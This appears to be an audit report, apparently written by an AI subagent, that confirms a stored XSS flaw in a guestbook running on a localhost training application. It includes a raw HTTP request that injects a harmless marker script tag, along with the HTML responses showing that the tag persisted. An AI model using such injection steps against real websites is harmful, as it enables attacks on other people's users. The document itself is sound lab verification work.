# H4 Audit — Independent Stored XSS Reproduction

**Hypothesis:** The guestbook message field at `vulnerabilities/xss_s/` is stored and rendered without sanitization, enabling stored XSS that persists across requests.

**Auditor method:** Independent subagent (no verifier evidence consulted).

**Target:** `http://localhost:4280/vulnerabilities/xss_s/`  
**Auth:** admin / password, security=low  
**Unique marker:** `audit_H4_k9m2x7` (auditor-chosen; not reused from any prior test)

## Steps performed

1. Authenticated via `POST /login.php` with CSRF `user_token`, confirmed session shows Security Level: low.
2. `GET /vulnerabilities/xss_s/` — observed form fields `txtName` (name) and `mtxMessage` (message), submit `btnSign=Sign Guestbook`.
3. Posted auditor-owned payload via raw HTTP (bypassing client-side `maxlength`):

```http
POST /vulnerabilities/xss_s/ HTTP/1.1
Host: localhost:4280
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=…; security=low

txtName=AudH4k9m2&mtxMessage=<script>/*audit_H4_k9m2x7*/</script>&btnSign=Sign+Guestbook
```

4. Separately, after ~1s, issued a fresh `GET /vulnerabilities/xss_s/` (new request, same session) to test persistence.

## Observations

### Immediate POST response (200)
Guestbook entry echoed as raw HTML (not entity-encoded):

```html
<div id="guestbook_comments">Name: AudH4k9m2<br />Message: <script>/*audit_H4_k9m2x7*/</script><br /></div>
```

### Later independent GET (200)
Same entry still present, still raw `<script>`:

```html
<div id="guestbook_comments">Name: AudH4k9m2<br />Message: <script>/*audit_H4_k9m2x7*/</script><br /></div>
```

Checks:
- `RAW_SCRIPT_PRESENT: True` — literal `<script>/*audit_H4_k9m2x7*/</script>` in response body
- `HTML_ENCODED_NEAR_MARKER: False` — no `&lt;script&gt;` encoding of the payload
- Marker survives across a distinct HTTP GET after POST → **stored**, not reflected-only

## Success criterion

Payload chosen by auditor is persisted server-side and re-emitted unsanitized as executable HTML/JS on a subsequent request. Met.

## Verdict

**audited-confirmed** — Independent reproduction of stored XSS at `vulnerabilities/xss_s/` (message field `mtxMessage`).
